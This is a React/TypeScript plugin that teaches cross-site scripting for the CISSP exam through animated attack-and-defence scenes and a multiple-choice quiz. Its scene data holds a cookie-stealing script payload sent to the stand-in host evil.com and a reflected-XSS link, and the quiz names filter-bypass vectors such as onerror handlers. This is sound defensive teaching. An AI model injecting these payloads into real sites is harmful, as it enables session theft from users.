/**
 * Plugin: xss-lab — Visual, animated & interactive guide to Cross-Site Scripting (XSS) for CISSP.
 *
 * Core mental model:
 *   XSS hijacks the VICTIM'S TRUST IN A SITE — attacker JavaScript sneaks into a trusted page
 *   and executes inside the victim's browser.
 *
 * Primary defenses:
 *   1. Context-aware output encoding (HTML, attribute, JS, URL) — turns code into harmless text.
 *   2. Content Security Policy (CSP) — browser blocks inline / untrusted script execution.
 *   3. Defense-in-depth: HttpOnly cookie flag stops document.cookie theft (does not fix XSS itself).
 *
 * props (all optional):
 *   rounds?: number   number of practice scenarios (default 6)
 */
import { useEffect, useMemo, useRef, useState } from 'react';
import {
  AlertTriangle,
  ArrowRight,
  Check,
  Code2,
  Cookie,
  Database,
  Link2,
  ShieldCheck,
  Sparkles,
  X,
} from 'lucide-react';
import { shuffle, type PluginViewProps, type RecallGameProps } from '../types';
import {
  choiceBtn,
  choiceDim,
  choiceIdle,
  choiceRight,
  choiceWrong,
  GameHeader,
  PlaybackBar,
  usePrefersReducedMotion,
  useShake,
  useStagger,
} from '../ui';
import {
  AttackerDevice,
  BrowserDevice,
  CalmWebPacket,
  DatabaseDevice,
  WebServerDevice,
} from './web-attack-ui';

type XssSceneId = 'stored_attack' | 'reflected_attack' | 'encoding_fix' | 'csp_fix';

interface XssSceneMeta {
  id: XssSceneId;
  shortLabel: string;
  title: string;
  safe: boolean;
  story: string;
  browserInput: string;
  browserResult: string;
  statusBar: string;
}

const XSS_SCENES: XssSceneMeta[] = [
  {
    id: 'stored_attack',
    shortLabel: 'Stored XSS',
    title: '1. Stored (Persistent) XSS — widest impact',
    safe: false,
    story: 'Attacker posts a malicious <script> comment into the database. Every visitor who opens the page receives it automatically — no special link needed!',
    browserInput: '<script>fetch("evil.com?c="+document.cookie)</script>',
    browserResult: 'Browser trusts forum.com → RUNS script → steals victim session!',
    statusBar: 'VULNERABLE: Stored <script> runs in EVERY visitor’s browser!',
  },
  {
    id: 'reflected_attack',
    shortLabel: 'Reflected XSS',
    title: '2. Reflected XSS — crafted link trap',
    safe: false,
    story: 'Attacker emails a crafted search link containing <script>. The server blindly echoes the URL parameter back into the HTML response.',
    browserInput: 'shop.com/search?q=<script>steal()</script>',
    browserResult: 'Server echoes raw input → victim browser executes script!',
    statusBar: 'VULNERABLE: Server echoes raw query param straight into HTML!',
  },
  {
    id: 'encoding_fix',
    shortLabel: 'Output Encoding',
    title: '3. Primary Fix — Context-Aware Output Encoding',
    safe: true,
    story: 'Before inserting data into HTML, attributes, JS, or URLs, the app encodes special characters (< → &lt;, > → &gt;). The browser prints plain text — NEVER executes code!',
    browserInput: '&lt;script&gt;steal()&lt;/script&gt;',
    browserResult: 'Displayed safely as literal text — zero script execution!',
    statusBar: 'BLOCKED: Context-aware output encoding neutralizes <script> into harmless text!',
  },
  {
    id: 'csp_fix',
    shortLabel: 'CSP + HttpOnly',
    title: '4. Defense-in-Depth — Content Security Policy (CSP)',
    safe: true,
    story: 'Even if an injection slips through, CSP (script-src \'self\') tells the browser to refuse inline/external scripts, and HttpOnly hides the session cookie from JavaScript.',
    browserInput: "Content-Security-Policy: script-src 'self'  |  Set-Cookie: sid=...; HttpOnly",
    browserResult: 'Browser blocks inline script + cookie invisible to document.cookie!',
    statusBar: 'BLOCKED: CSP stops inline script execution & HttpOnly shields session cookies!',
  },
];

const sceneById = (id: XssSceneId) => XSS_SCENES.find((s) => s.id === id)!;

/** Animated XSS Attack vs. Defense SVG Theater. */
function XssSceneSvg({
  sceneId,
  hideHint = false,
  replayKey,
}: {
  sceneId: XssSceneId;
  hideHint?: boolean;
  replayKey: string | number;
}) {
  const reduced = usePrefersReducedMotion();
  const meta = sceneById(sceneId);
  const isStored = sceneId === 'stored_attack' || sceneId === 'encoding_fix';
  const isSafe = meta.safe;

  return (
    <div
      className={`relative overflow-hidden rounded-2xl border bg-gradient-to-b from-slate-900 via-slate-900 to-slate-950 p-2 transition-colors duration-300 ${
        hideHint
          ? 'border-violet-500/45'
          : isSafe
            ? 'border-emerald-500/50 shadow-md shadow-emerald-500/10'
            : 'border-rose-500/60 shadow-md shadow-rose-500/15'
      }`}
    >
      <svg
        viewBox="0 0 560 242"
        className="mx-auto block h-auto w-full"
        role="img"
        aria-label={`Animated XSS diagram: ${meta.title}`}
      >
        {/* Top pill */}
        <g transform="translate(14, 10)">
          <rect
            x="0"
            y="0"
            width={hideHint ? 168 : 228}
            height="22"
            rx="11"
            fill="#0f172a"
            stroke={hideHint ? '#8b5cf6' : isSafe ? '#10b981' : '#f43f5e'}
            strokeWidth="1.2"
          />
          <text x={hideHint ? 84 : 114} y="14.5" textAnchor="middle" fill="#f8fafc" fontSize="9" fontWeight="900">
            {hideHint ? 'XSS · IDENTIFY ATTACK / FIX' : `XSS · ${meta.shortLabel.toUpperCase()}`}
          </text>
        </g>
        <text x="546" y="24" textAnchor="end" fill="#64748b" fontSize="8.2" fontWeight="700">
          TARGET: VICTIM’S BROWSER
        </text>

        {/* Wires */}
        <line x1="106" y1="104" x2="226" y2="104" stroke="#f43f5e" strokeWidth="2.4" className="mem-dash-flow" />
        <line
          x1="286"
          y1="104"
          x2="404"
          y2="104"
          stroke={isSafe ? '#10b981' : '#f43f5e'}
          strokeWidth="2.6"
          className="mem-dash-flow"
        />
        {/* Cookie exfil wire (only in vulnerable attack mode) */}
        {!isSafe && (
          <path
            d="M 466 146 C 466 188, 72 188, 72 146"
            fill="none"
            stroke="#f59e0b"
            strokeWidth="2.2"
            strokeDasharray="5 5"
            className="mem-dash-flow"
          />
        )}

        {/* Left: Attacker */}
        <AttackerDevice
          x={72}
          y={104}
          label="ATTACKER"
          sub={isStored ? 'Posts <script>' : 'Sends evil URL'}
          screenText="<script>"
        />

        {/* Center: Web App Server + optional DB (for Stored / Encoding) */}
        <WebServerDevice
          x={256}
          y={isStored ? 88 : 104}
          label={isStored ? 'FORUM APP' : 'SHOP APP'}
          sub={
            sceneId === 'encoding_fix'
              ? 'Encodes Output'
              : sceneId === 'csp_fix'
                ? 'Sends CSP Header'
                : 'No Encoding'
          }
          accent={isSafe ? '#10b981' : '#8b5cf6'}
          statusColor={isSafe ? '#22c55e' : '#f43f5e'}
          badge={
            sceneId === 'encoding_fix'
              ? { text: 'OUTPUT ENCODER', fill: '#059669' }
              : sceneId === 'csp_fix'
                ? { text: 'CSP + HttpOnly', fill: '#059669' }
                : undefined
          }
        />

        {isStored && (
          <DatabaseDevice
            x={256}
            y={170}
            label="COMMENTS DB"
            sub="Stores payload"
            accent={sceneId === 'encoding_fix' ? '#10b981' : '#f59e0b'}
          />
        )}

        {/* Right: Victim Browser */}
        <BrowserDevice
          x={466}
          y={104}
          url={isStored ? 'https://forum.com' : 'https://shop.com?q=...'}
          title="VICTIM’S BROWSER"
          sub={isSafe ? 'Safe — Zero Execution' : 'Runs Attacker JS!'}
          accent={isSafe ? '#10b981' : '#38bdf8'}
          danger={!isSafe}
          bodyLine1={
            sceneId === 'encoding_fix'
              ? '&lt;script&gt;...'
              : sceneId === 'csp_fix'
                ? 'CSP BLOCKED JS!'
                : '<script>RUNS!</script>'
          }
          bodyLine2={
            sceneId === 'encoding_fix'
              ? 'Rendered as plain text'
              : sceneId === 'csp_fix'
                ? "script-src 'self'"
                : 'Hijacks DOM / Session'
          }
          shieldLabel={sceneId === 'csp_fix' ? 'CSP SHIELD' : sceneId === 'encoding_fix' ? 'ENCODED' : undefined}
          cookieLabel={sceneId === 'csp_fix' ? 'Cookie: HttpOnly (Safe)' : isSafe ? 'Cookie: Safe' : 'Cookie: STOLEN!'}
        />

        {/* Calm Packets */}
        <g key={`${sceneId}-${replayKey}`}>
          {/* Packet 1: Attacker -> Server */}
          <CalmWebPacket
            path="M 110 104 L 222 104"
            dur="4.4s"
            staticX={166}
            staticY={104}
            label="<script>"
            fill="#e11d48"
            width={62}
            reduced={reduced}
          />
          {/* Packet 2: Server -> Victim Browser */}
          <CalmWebPacket
            path="M 290 104 L 400 104"
            dur="4.6s"
            begin="-1.4s"
            staticX={345}
            staticY={104}
            label={
              sceneId === 'encoding_fix'
                ? '&lt;script&gt;'
                : sceneId === 'csp_fix'
                  ? 'CSP BLOCKS'
                  : 'RAW <script>'
            }
            fill={isSafe ? '#059669' : '#e11d48'}
            width={78}
            reduced={reduced}
          />
          {/* Packet 3: Stolen Cookie returning to attacker in vulnerable modes */}
          {!isSafe && (
            <CalmWebPacket
              path="M 466 150 C 466 188, 72 188, 72 150"
              dur="5.2s"
              begin="-2.6s"
              staticX={270}
              staticY={184}
              label="SESSION COOKIE"
              fill="#d97706"
              width={92}
              reduced={reduced}
            />
          )}
        </g>

        {/* Bottom status bar */}
        <g transform="translate(14, 206)">
          <rect
            x="0"
            y="0"
            width="532"
            height="24"
            rx="9"
            fill={hideHint ? '#1e293b' : isSafe ? '#064e3b' : '#4c0519'}
            stroke={hideHint ? '#8b5cf6' : isSafe ? '#10b981' : '#f43f5e'}
            strokeWidth="1.2"
          />
          <text
            x="266"
            y="15.5"
            textAnchor="middle"
            fill={hideHint ? '#ddd6fe' : isSafe ? '#d1fae5' : '#ffe4e6'}
            fontSize="9"
            fontWeight="800"
          >
            {hideHint ? 'XSS: ATTACKER INJECTS SCRIPT THAT EXECUTES IN THE VICTIM’S BROWSER' : meta.statusBar}
          </text>
        </g>
      </svg>
    </div>
  );
}

/* ========================================================================== */
/* LEARN / REVIEW VIEW                                                        */
/* ========================================================================== */

export function XssLabView({ mode }: PluginViewProps) {
  const ctl = useStagger(4, 3800, mode === 'learn');
  const [selected, setSelected] = useState<XssSceneId>('stored_attack');

  const isAuto = mode === 'learn' && !ctl.done;
  const activeId: XssSceneId =
    isAuto && ctl.shown >= 1 && ctl.shown <= 4 ? XSS_SCENES[ctl.shown - 1].id : selected;
  const meta = sceneById(activeId);

  const pick = (id: XssSceneId) => {
    if (!ctl.done) ctl.showAll();
    setSelected(id);
  };

  return (
    <div className="space-y-3">
      {mode === 'learn' && <PlaybackBar ctl={ctl} total={4} label="XSS: Watch how script executes, then neutralize it" />}

      {/* Interactive scene switcher */}
      <div className="grid grid-cols-2 gap-1.5 sm:grid-cols-4">
        {XSS_SCENES.map((s, idx) => {
          const active = activeId === s.id;
          const Icon = s.id === 'stored_attack' ? Database : s.id === 'reflected_attack' ? Link2 : s.id === 'encoding_fix' ? Code2 : ShieldCheck;
          return (
            <button
              key={s.id}
              type="button"
              onClick={() => pick(s.id)}
              className={`inline-flex items-center justify-center gap-1.5 rounded-xl border px-2.5 py-2 text-xs font-bold transition ${
                active
                  ? s.safe
                    ? 'border-emerald-500 bg-emerald-600 text-white shadow-xs'
                    : 'border-rose-500 bg-rose-600 text-white shadow-xs'
                  : ctl.done || ctl.shown > idx
                    ? 'border-slate-200/80 bg-white text-slate-700 hover:border-violet-400/60 dark:border-slate-800 dark:bg-slate-900 dark:text-slate-200'
                    : 'border-dashed border-slate-200/70 text-slate-400 opacity-45 dark:border-slate-800'
              }`}
            >
              <Icon className="h-3.5 w-3.5 shrink-0" /> {s.shortLabel}
            </button>
          );
        })}
      </div>

      {/* Live Animated SVG */}
      <XssSceneSvg sceneId={activeId} replayKey={activeId} />

      {/* Live HTML/Defense explanation box */}
      <div
        key={activeId}
        className={`mem-fade-up space-y-2 rounded-2xl border p-3.5 ${
          meta.safe ? 'border-emerald-500/35 bg-emerald-500/10' : 'border-rose-500/35 bg-rose-500/10'
        }`}
      >
        <div className="text-sm font-extrabold text-slate-900 dark:text-white">{meta.title}</div>
        <p className="text-xs leading-relaxed text-slate-700 dark:text-slate-200">{meta.story}</p>
        <div className="rounded-xl bg-slate-950 px-3 py-2 font-mono text-[11px] text-slate-100">
          <div className={meta.safe ? 'text-emerald-400' : 'text-rose-400'}>{meta.browserInput}</div>
          <div className="mt-0.5 text-[10px] text-slate-400">→ {meta.browserResult}</div>
        </div>
      </div>

      {/* CISSP high-yield summary chips */}
      {(ctl.shown >= 4 || ctl.done) && (
        <div className="mem-fade-up grid gap-2 sm:grid-cols-3">
          <div className="rounded-xl border border-emerald-500/30 bg-emerald-500/5 p-2.5 text-[11px] leading-relaxed text-slate-700 dark:text-slate-200">
            <div className="mb-1 flex items-center gap-1 font-bold text-emerald-700 dark:text-emerald-300">
              <Code2 className="h-3.5 w-3.5" /> Primary Fix: Output Encoding
            </div>
            Encode untrusted data for its exact context (HTML body, attribute, JS, URL). Input blacklisting alone is easily bypassed.
          </div>
          <div className="rounded-xl border border-sky-500/30 bg-sky-500/5 p-2.5 text-[11px] leading-relaxed text-slate-700 dark:text-slate-200">
            <div className="mb-1 flex items-center gap-1 font-bold text-sky-700 dark:text-sky-300">
              <Sparkles className="h-3.5 w-3.5" /> 3 XSS Types
            </div>
            <strong>Stored</strong> (in DB, widest impact) · <strong>Reflected</strong> (crafted URL) ·{' '}
            <strong>DOM-based</strong> (client JS sink like <code>innerHTML</code>).
          </div>
          <div className="rounded-xl border border-amber-500/30 bg-amber-500/5 p-2.5 text-[11px] leading-relaxed text-slate-700 dark:text-slate-200">
            <div className="mb-1 flex items-center gap-1 font-bold text-amber-700 dark:text-amber-300">
              <Cookie className="h-3.5 w-3.5" /> CSP &amp; HttpOnly
            </div>
            <strong>CSP</strong> blocks unauthorized scripts in the browser. <strong>HttpOnly</strong> protects cookies from{' '}
            <code>document.cookie</code>, but does NOT stop DOM hijacking.
          </div>
        </div>
      )}
    </div>
  );
}

/* ========================================================================== */
/* INTERACTIVE PRACTICE / RECALL GAME                                         */
/* ========================================================================== */

interface XssQuestion {
  sceneId: XssSceneId;
  prompt: string;
  answer: string;
  distractors: string[];
  explanation: string;
}

const XSS_QUESTIONS: XssQuestion[] = [
  {
    sceneId: 'encoding_fix',
    prompt: 'What is the PRIMARY secure-coding defense against Cross-Site Scripting (XSS)?',
    answer: 'Context-aware output encoding',
    distractors: [
      'Blacklisting the word "<script>" on input',
      'Enabling HTTPS / TLS 1.3 only',
      'Adding SameSite=Strict to cookies',
    ],
    explanation: 'Context-aware output encoding converts special characters (e.g., < to &lt;) for HTML/attribute/JS/URL context so browsers treat data as text, never code.',
  },
  {
    sceneId: 'csp_fix',
    prompt: 'Which HTTP response header provides browser-enforced defense-in-depth against XSS by restricting where scripts can load and blocking inline JavaScript?',
    answer: 'Content Security Policy (CSP)',
    distractors: [
      'HTTP Strict Transport Security (HSTS)',
      'Cross-Origin Resource Sharing (CORS)',
      'Anti-CSRF synchronizer token',
    ],
    explanation: 'Content Security Policy (CSP) lets the server tell the browser which script sources are allowed (e.g., script-src \'self\'), blocking injected inline scripts.',
  },
  {
    sceneId: 'stored_attack',
    prompt: 'An attacker posts a comment containing JavaScript into a support portal database. Every customer who views the thread is compromised without clicking any special link. Which XSS type is this?',
    answer: 'Stored (Persistent) XSS',
    distractors: ['Reflected XSS', 'DOM-based XSS', 'Cross-Site Request Forgery (CSRF)'],
    explanation: 'Stored (Persistent) XSS saves the payload on the server/database and hits every visitor automatically — giving it the widest impact.',
  },
  {
    sceneId: 'reflected_attack',
    prompt: 'Client-side JavaScript reads window.location.hash and writes it directly into element.innerHTML without ever sending the payload to the server. Which XSS type is this?',
    answer: 'DOM-based XSS',
    distractors: ['Stored XSS', 'Reflected XSS', 'Server-Side Request Forgery (SSRF)'],
    explanation: 'DOM-based XSS occurs entirely inside client-side JavaScript sinks (like innerHTML or eval) — the server may never see the payload.',
  },
  {
    sceneId: 'csp_fix',
    prompt: 'A developer sets the HttpOnly flag on session cookies. How does this help during an XSS attack?',
    answer: 'Blocks JavaScript from reading the session cookie via document.cookie',
    distractors: [
      'Completely eliminates all XSS vulnerabilities on the page',
      'Encodes HTML output automatically in the browser',
      'Stops the browser from sending cookies on cross-site form posts',
    ],
    explanation: 'HttpOnly prevents injected JavaScript from stealing session cookies via document.cookie — great defense-in-depth, though XSS can still hijack page actions.',
  },
  {
    sceneId: 'reflected_attack',
    prompt: 'Why is simply blacklisting "<script>" tags on input considered a weak XSS defense on the CISSP exam?',
    answer: 'Attackers easily bypass blacklists using event handlers (<img onerror=...>) or alternate encodings',
    distractors: [
      'Browsers ignore <script> tags by default',
      'Blacklisting breaks TLS encryption',
      'Output encoding only works on SQL queries',
    ],
    explanation: 'Blacklists miss endless bypasses (<img onerror=...>, <svg onload=...>, mixed case/encodings). Always use context-aware output encoding + CSP.',
  },
];

export function XssLabRecall({ props, onComplete }: RecallGameProps) {
  const count = typeof props.rounds === 'number' ? Math.max(4, Math.min(XSS_QUESTIONS.length, props.rounds)) : 6;
  const rounds = useMemo(
    () =>
      shuffle(XSS_QUESTIONS)
        .slice(0, count)
        .map((q) => ({ ...q, options: shuffle([q.answer, ...q.distractors]) })),
    [count]
  );

  const [idx, setIdx] = useState(0);
  const [picked, setPicked] = useState<string | null>(null);
  const [results, setResults] = useState<boolean[]>([]);
  const [misses, setMisses] = useState<string[]>([]);
  const [start] = useState(() => Date.now());
  const timerRef = useRef<number | null>(null);
  const { shake, isShaking } = useShake();

  useEffect(() => () => { if (timerRef.current) window.clearTimeout(timerRef.current); }, []);

  const round = rounds[idx];
  const answered = picked !== null;
  const isRight = picked === round.answer;

  const advance = (nextRes: boolean[], nextMisses: string[]) => {
    if (timerRef.current) { window.clearTimeout(timerRef.current); timerRef.current = null; }
    if (idx + 1 >= rounds.length) {
      onComplete({
        correct: nextRes.filter(Boolean).length,
        total: rounds.length,
        hintsUsed: 0,
        durationMs: Date.now() - start,
        misses: nextMisses,
      });
    } else {
      setIdx(idx + 1);
      setPicked(null);
    }
  };

  const choose = (opt: string) => {
    if (answered) return;
    setPicked(opt);
    const ok = opt === round.answer;
    if (!ok) shake(opt);
    const nextRes = [...results, ok];
    const nextMisses = ok ? misses : [...misses, `${round.answer} — ${round.explanation}`];
    setResults(nextRes);
    setMisses(nextMisses);
    if (ok) {
      timerRef.current = window.setTimeout(() => advance(nextRes, nextMisses), 1400);
    }
  };

  return (
    <div>
      <GameHeader
        title="XSS Defense Drill"
        instructions="Inspect the animated browser flow and choose the best CISSP answer."
        round={idx}
        rounds={rounds.length}
        results={results}
      />
      <div key={idx} className="mem-fade-up space-y-3">
        <XssSceneSvg sceneId={round.sceneId} hideHint={!answered} replayKey={`${idx}-${answered}`} />
        <p className="rounded-2xl border border-slate-200/80 bg-white px-3.5 py-2.5 text-sm leading-relaxed text-slate-800 dark:border-slate-800 dark:bg-slate-900 dark:text-slate-100">
          {round.prompt}
        </p>
        <div className="grid gap-2">
          {round.options.map((opt) => {
            const tone = !answered
              ? choiceIdle
              : opt === round.answer
                ? choiceRight
                : opt === picked
                  ? choiceWrong
                  : choiceDim;
            return (
              <button
                key={opt}
                type="button"
                disabled={answered}
                onClick={() => choose(opt)}
                className={`${choiceBtn} ${tone} flex items-center justify-between gap-2 ${isShaking(opt) ? 'mem-shake' : ''}`}
              >
                <span>{opt}</span>
                {answered && opt === round.answer && <Check className="h-4 w-4 shrink-0 text-emerald-500" />}
                {answered && opt === picked && opt !== round.answer && <X className="h-4 w-4 shrink-0 text-rose-500" />}
              </button>
            );
          })}
        </div>
        {answered && (
          <div
            className={`mem-fade-up flex flex-wrap items-center justify-between gap-2.5 rounded-2xl border px-3.5 py-2.5 text-xs leading-relaxed ${
              isRight
                ? 'border-emerald-500/35 bg-emerald-500/10 text-emerald-900 dark:text-emerald-100'
                : 'border-rose-500/40 bg-rose-500/10 text-rose-900 dark:text-rose-100'
            }`}
          >
            <div className="flex min-w-0 flex-1 items-start gap-2">
              {isRight ? <ShieldCheck className="mt-0.5 h-4 w-4 shrink-0 text-emerald-500" /> : <AlertTriangle className="mt-0.5 h-4 w-4 shrink-0 text-rose-500" />}
              <span>
                <strong>{isRight ? 'Correct!' : 'Watch out!'} </strong>
                {round.explanation}
              </span>
            </div>
            <button
              type="button"
              autoFocus={!isRight}
              onClick={() => advance(results, misses)}
              className="inline-flex shrink-0 items-center gap-1 rounded-xl bg-violet-600 px-3.5 py-1.5 text-xs font-bold text-white hover:bg-violet-500"
            >
              {idx + 1 >= rounds.length ? 'Finish' : 'Next'} <ArrowRight className="h-3.5 w-3.5" />
            </button>
          </div>
        )}
      </div>
    </div>
  );
}
